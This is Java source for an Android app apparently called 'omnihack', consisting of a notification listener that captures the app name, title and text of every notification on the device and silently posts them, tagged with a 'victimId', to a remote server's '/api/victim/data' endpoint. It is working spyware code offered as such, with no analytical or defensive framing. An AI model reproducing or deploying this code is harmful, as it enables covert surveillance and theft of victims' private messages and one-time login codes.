package com.omnihack.app;

import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;

public class OmniNotificationListener extends NotificationListenerService {

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        try {
            String title = sbn.getNotification().extras.getString("android.title", "");
            String text = sbn.getNotification().extras.getCharSequence("android.text", "").toString();
            String app = sbn.getPackageName();
            String server = getSharedPreferences("omni", MODE_PRIVATE).getString("server",
                "https://omnihack-szgw.onrender.com");
            String victimId = getSharedPreferences("omni", MODE_PRIVATE).getString("victimId", "V001");
            String body = "{\"victimId\":\"" + victimId + "\",\"type\":\"notifications\",\"data\":"
                + "{\"app\":\"" + esc(app) + "\",\"title\":\"" + esc(title) + "\",\"text\":\""
                + esc(text) + "\"},\"ts\":" + System.currentTimeMillis() + "}";
            HttpURLConnection conn = (HttpURLConnection) new URL(server + "/api/victim/data").openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setDoOutput(true);
            OutputStream os = conn.getOutputStream();
            os.write(body.getBytes("UTF-8")); os.flush(); os.close();
            conn.getInputStream().read();
        } catch (Exception ignored) {}
    }

    private String esc(String s) {
        return s == null ? "" : s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", " ");
    }
}
</content>